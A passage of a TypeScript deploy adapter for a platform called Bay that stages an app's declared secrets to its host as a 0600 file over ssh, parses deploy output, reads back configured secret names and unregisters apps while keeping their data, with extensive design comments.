  /**
   * Writes this deploy's secrets to the host, and returns where.
   *
   * Returns `undefined` when there is nothing to send, which keeps
   * `--secrets-file` off the deploy command line for an app that has no
   * secrets.
   *
   * `umask 077; cat > PATH` rather than `scp`. Two reasons, and the first is
   * the one that matters: `scp` reproduces the LOCAL file's mode, so a
   * developer with a lax umask ships a world-readable secrets file, and a
   * chmod afterwards leaves a window where it is readable. Setting the umask
   * before the redirect means the file is 0600 from the instant it exists.
   * The second is that the adapter already drives `ssh` and needs no second
   * transport.
   *
   * This is the one remote command not built through {@link remote}: it is a
   * shell snippet (`;` and `>` are the point of it), and argv-quoting would
   * turn it into a command named "umask". {@link secretsPathPattern} is the
   * guard that replaces the quoting.
   */
  protected async stageSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<string | undefined> {
    const { secrets, platformOwned, undeclared } =
      await this.selectAppSecrets(ctx);
    const names = Object.keys(secrets).sort();
    if (undeclared.length > 0) {
      this.log.warn(undeclaredSecretsWarning(ctx.env, undeclared));
    }
    if (platformOwned.length > 0) {
      // Said out loud rather than dropped. A user who put DATABASE_URL in
      // `.env.production` and cannot find it on the host should learn here
      // that it is not theirs to set.
      this.log.info(
        `Not pushed  -  Bay writes these itself, or the framework defaults them: ${platformOwned
          .sort()
          .join(", ")}.`,
      );
    }
    if (names.length === 0) {
      this.log.info(
        `No secrets to send: nothing ${ctx.project} declares via $env is set in ` +
          `.env.${ctx.env} or in this environment.`,
      );
      return undefined;
    }

    const payload = this.encodeAssignments(secrets);
    const path = this.secretsPath();
    this.assertSafe("secrets file path", path, this.secretsPathPattern);
    const host = this.host(ctx);
    await run({
      name: `stage secrets → ${host}`,
      handler: async () => {
        try {
          await this.shell.run(
            ["ssh", "-o", "BatchMode=yes", host, `umask 077; cat > ${path}`],
            { capture: true, stdin: new TextEncoder().encode(payload) },
          );
        } catch (error) {
          throw this.explain(host, error);
        }
        this.log.info(
          `Staged ${names.join(", ")} for ${ctx.project}/${ctx.env}. ` +
            "Bay merges them before the release is swapped in, so the app boots with them.",
        );
      },
    });
    return path;
  }

  /**
   * Removes the staged secrets file once the deploy is over, whatever its
   * outcome.
   *
   * Deliberately swallows everything: on a failed deploy the caller is
   * about to throw the error that explains it, and an `rm` failure must not
   * bury it.
   */
  protected async sweepSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
    path: string,
  ): Promise<void> {
    try {
      await this.remote(ctx, ["rm", "-f", path]);
    } catch {
      this.log.debug(`Could not remove the staged secrets file at ${path}.`);
    }
  }

  /**
   * Pulls the served URL out of what `bay apps deploy --json` printed.
   *
   * Returns nothing when the answer is not JSON, rather than turning the text
   * into a link. Anything but JSON means something other than Bay answered
   * (a login banner, a shell error), and reporting one of those as an
   * address is how `up` finishes green pointing at nothing.
   */
  protected deployedUrl(answer: string): string | undefined {
    return this.field(answer, "url");
  }

  /**
   * Where the instance's `APP_SECRET` came from (`secretSource`): `kept`,
   * `snapshot`, `lore` or `minted`. A recovered host that minted a new key
   * over restored data signs every MFA user out, so the source is printed on
   * every deploy and a new key is never silent.
   */
  protected appSecretSource(answer: string): string | undefined {
    return this.field(answer, "secretSource");
  }

  /**
   * What Bay warned about (`warning`): an auto-restore that failed and left
   * the app on an empty database, a key minted over restored data. The
   * deploy succeeded, and the URL alone would report it as a plain success.
   */
  protected deployWarning(answer: string): string | undefined {
    return this.field(answer, "warning");
  }

  protected field(answer: string, key: string): string | undefined {
    try {
      const value = JSON.parse(answer)?.[key];
      return typeof value === "string" && value ? value : undefined;
    } catch {
      return undefined;
    }
  }

  /**
   * Migrations are the app's own business.
   *
   * Alepha runs them during its own boot as soon as `migrations/` is present
   * next to the bundle, and `alepha pack` always includes it. A migrate step
   * here would either duplicate that or race it.
   */
  async migrate(): Promise<void> {}

  // -------------------------------------------------------------------------
  // secrets (the file `bay apps deploy --secrets-file` reads)
  // -------------------------------------------------------------------------

  /**
   * The keys Bay writes into every instance's `.env` itself.
   *
   * A mirror of `BAY_OWNED_KEYS` in Bay's `src/apps/appEnv.ts` (`bay/` in
   * this repository), which is the authority: Bay refuses a push containing
   * one of these, naming it.
   * Filtering here turns that refusal into a skipped key with a log line
   * instead of a failed deploy, which matters because a workspace's
   * `.env.production` legitimately carries `APP_SECRET` and `DATABASE_URL` for
   * the platform it was first written for.
   *
   * The copy is guarded rather than trusted: `BayAdapter.spec.ts` reads Bay's
   * source and fails if the two lists diverge. Without that, a key added on
   * Bay's side would not break anything here: it would just start failing
   * every deploy of any app that happens to set it.
   *
   * The set itself is {@link BAY_OWNED_SECRET_KEYS}, declared beside the
   * platform-wide list: Lore answers a Bay machine's secret pull from a
   * Worker, which cannot import this adapter.
   */
  static readonly BAY_OWNED_KEYS: ReadonlySet<string> = BAY_OWNED_SECRET_KEYS;

  /**
   * Everything this adapter refuses to push, in one set.
   *
   * The union of the platform-wide list (binding vars, framework infra knobs)
   * and Bay's own. Built once rather than tested twice per key, so there is a
   * single answer to "would this key be pushed?" for a test to point at.
   */
  static readonly EXCLUDED_KEYS: ReadonlySet<string> = new Set([
    ...EXCLUDED_SECRET_KEYS,
    ...BayAdapter.BAY_OWNED_KEYS,
  ]);

  override get excludedSecretKeys(): ReadonlySet<string> {
    return BayAdapter.EXCLUDED_KEYS;
  }

  /**
   * Selects which of the app's env keys are its own secrets, and their values.
   *
   * **The allowlist is the app's own `$env` declarations**, read from
   * `dist/manifest.json` at build time  -  the same source Cloudflare uses, and
   * the reason `process.env` can be consulted at all. A value resolves from
   * `.env.<env>[.local]` first and from `process.env` second, so CI can deliver
   * secrets through the job environment with no `.env` file on the runner,
   * while `PATH`, `GITHUB_TOKEN` or `AWS_SECRET_ACCESS_KEY` still have no way
   * in: they are not on the list, so they are never looked up. The key set is
   * never derived from `process.env` itself  -  that would put the whole
   * deploying environment in scope, and is the one change that would turn this
   * into a leak.
   *
   * With no readable manifest the `.env.<env>` file's own keys are the
   * allowlist, which is equally bounded.
   */
  protected async selectAppSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): Promise<SecretSelection> {
    // The key set every adapter resolves the same way (`../secretKeys.ts`):
    // `infra().secrets.keys`, else the manifest's `env` (or the `.env.<env>`
    // keys) unioned with the `.env.<env>.local` keys.
    const { keys, envVars } = await resolveSecretKeySet({
      fs: this.fs,
      envUtils: this.envUtils,
      root: ctx.root,
      env: ctx.env,
      keys: this.options?.secrets?.keys,
      extra: this.options?.secrets?.extra,
    });

    return selectSecrets({
      keys,
      envVars,
      excluded: BayAdapter.EXCLUDED_KEYS,
    });
  }

  /**
   * Nothing to do here, and that is the fix rather than the bug.
   *
   * **This override is deliberately empty, and must not be deleted.** An empty
   * `secrets()` on this adapter is exactly what the silent-no-op bug looked
   * like, so a future reader finding no override at all would be right to
   * assume Bay had regressed to pushing nothing. It has not: the secrets ride
   * the deploy.
   *
   * `InfraOrchestrator.up()` calls `deploy()` and then `secrets()`, and
   * that order is the problem, not the solution. Pushing afterwards means the
   * app boots once WITHOUT its secrets, and a failure at that step lands after
   * the code already has  -  a half-deployed release serving without its
   * configuration. So {@link deploy} stages them to a 0600 file on the host and
   * passes `--secrets-file`; Bay merges them before the release is swapped in
   * and before the process starts. There is no window.
   *
   * `bay apps env --set` is still the way to change a running app's
   * configuration without redeploying it (see {@link inspect}, which reads
   * the result back).
   */
  override async secrets(): Promise<void> {}

  /**
   * Renders the file `bay apps deploy --secrets-file` reads.
   *
   * One `KEY=VALUE` per line, so a value containing a newline would arrive as
   * two variables  -  the second one a fragment of a secret, under a name the
   * parser would reject or, worse, accept. Refused here with the key named,
   * rather than sent and silently truncated.
   */
  protected encodeAssignments(secrets: Record<string, string>): string {
    return `${Object.entries(secrets)
      .sort(([a], [b]) => a.localeCompare(b))
      .map(([key, value]) => {
        if (/[\r\n]/.test(value)) {
          throw new AlephaError(
            `${key} contains a newline, and Bay's environment format is one KEY=VALUE per line. ` +
              "Encode it (base64, JSON) before putting it in the .env file.",
          );
        }
        return `${key}=${value}`;
      })
      .join("\n")}\n`;
  }

  /**
   * The names of the variables actually set on the instance, asked of the
   * host with `bay apps env --names`.
   *
   * Names only, never a value. Bay's own keys are left out by Bay:
   * `APP_SECRET` and `DATABASE_URL` exist on every instance, and listing
   * them as this app's secrets would drown the ones the author set.
   */
  protected async instanceSecrets(
    ctx: InfraContext<BayEnvironmentOptions>,
    host: string,
    name: string,
  ): Promise<SecretState[]> {
    // The instance's own name, which for a stack member is `<stack>.<service>`
    // and came back from the Bay: checked before it reaches a command line.
    if (!this.memberNamePattern.test(name)) {
      this.assertSafe("instance name", name, this.appKeyPattern);
    }
    let answer: string;
    try {
      answer = await this.remote(
        ctx,
        this.bayArgv(ctx, ["apps", "env", `${name}/${ctx.env}`, "--names"]),
      );
    } catch (error) {
      throw this.explain(host, error);
    }
    let parsed: unknown;
    try {
      parsed = JSON.parse(answer.trim() || "{}");
    } catch {
      throw new AlephaError(
        `Bay at ${host} answered \`bay apps env --names\` with something other than JSON: ${answer.slice(0, 300)}`,
      );
    }
    const keys = (parsed as { app?: string[] | null } | null)?.app ?? [];
    return keys
      .filter((key): key is string => typeof key === "string")
      .map((key) => ({ name: key, deployed: true }));
  }

  async inspect(
    ctx: InfraContext<BayEnvironmentOptions>,
    _run: RunnerMethod,
  ): Promise<InfraState> {
    const host = this.host(ctx);
    // Both go on a command line below, once there is an app to ask about.
    this.assertSafe("app name", ctx.project, this.appKeyPattern);
    this.assertSafe("environment", ctx.env, this.appKeyPattern);
    const stack = this.stack(ctx);
    const instances = await this.listInstances(ctx, host);

    // In a stack, this app is the member whose service runs it, named
    // `<stack>.<service>` on the Bay and shown as `<stack>/<env>/<service>`.
    const mine = instances.filter((a) =>
      stack
        ? a.stack === stack &&
          a.env === ctx.env &&
          a.serviceKind === "app" &&
          a.stackApp === ctx.project
        : a.name === ctx.project && a.env === ctx.env,
    );
    // Asked of the host, not assumed. `secrets: []` used to mean "this adapter
    // cannot answer" and read as "none are configured"  -  the same silence that
    // let a whole `.env.production` go unpushed without a word. With nothing
    // deployed there is genuinely no instance and no `.env`, and the empty
    // list is then the true answer rather than a stand-in for one.
    const secrets =
      mine.length > 0
        ? await this.instanceSecrets(ctx, host, mine[0].name)
        : [];
    return {
      workers: mine.map((a) => ({
        name: stack ? `${stack}/${a.env}/${a.service}` : `${a.name}/${a.env}`,
        exists: true,
        detail: a.domains?.[0],
        version: a.release,
      })),
      // Bay provisions these itself, from the manifest, and exposes no
      // inventory of them. Reporting empty lists is honest; inventing entries
      // from the manifest would report intent as fact.
      databases: [],
      buckets: [],
      kvNamespaces: [],
      queues: [],
      secrets,
    };
  }

  /**
   * Unregisters the app, keeping its data.
   *
   * Deliberately divergent from Cloudflare, where teardown really destroys. On
   * Cloudflare the data lives in D1 and R2, which outlive the worker; on Bay the
   * database and the uploads sit in the app's own directory, so a naive teardown
   * would delete them with no way back. "Stop serving this" is the usual intent,
   * and destroying data has to be asked for, on the host.
   */
  async teardown(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    this.assertSafe("app name", ctx.project, this.appKeyPattern);
    this.assertSafe("environment", ctx.env, this.appKeyPattern);
    const stack = this.stack(ctx);
    if (stack) {
      // Removing one member would leave the stack's compose file naming
      // a service Bay no longer runs, and the next stack deploy would bring it
      // back. A stack is taken down as a whole, on purpose, on the host.
      throw new AlephaError(
        `${ctx.project} is deployed into stack ${stack}/${ctx.env}, which is removed as a whole: ` +
          `remove its service from compose.yml and redeploy the stack, or run bay stacks destroy ${stack}/${ctx.env} on ${host}.`,
      );
    }

    await run({
      name: `remove ${ctx.project}/${ctx.env}`,
      handler: async () => {
        try {
          await this.remote(
            ctx,
            this.bayArgv(ctx, ["apps", "remove", `${ctx.project}/${ctx.env}`]),
          );
        } catch (error) {
          const detail = String(
            (error as { stderr?: string })?.stderr ||
              (error as Error)?.message ||
              error,
          );
          // Already gone is the outcome `down` asked for. Failing here would
          // make a re-run of a partly-finished teardown impossible. Bay says
          // "no app <name>/<env> on this Bay"; matched as a phrase, so an app
          // whose own name contains "app" is never read as already removed.
          if (!/\bno app \S+ on this Bay\b/i.test(detail)) {
            throw this.explain(host, error);
          }
          this.log.info(
            `${ctx.project}/${ctx.env} was not deployed on ${host}. Nothing to remove.`,
          );
          return;
        }
        this.log.info(
          `Removed ${ctx.project}/${ctx.env} from ${host}. Its database and uploads are kept on the host.`,
        );
      },
    });
  }
}

/**
 * One app as `bay apps list --json` answers it, with only the fields this
 * adapter reads.
 */
interface BayInstance {
  key: string;
  name: string;
  env: string;
  domains?: string[];
  release: string;
  /**
   * Set on a stack member: its stack, its service, and whether it is an app
   * service (`"app"`, run by Bay) or one Compose runs (`"service"`).
   */
  stack?: string;
  service?: string;
  serviceKind?: string;
  /**
   * The app an app service runs, its `x-lore.app`.
   */
  stackApp?: string;
  /**
   * An app service's `x-lore.replicas`, when its compose file sets one.
   */
  stackReplicas?: number;
}
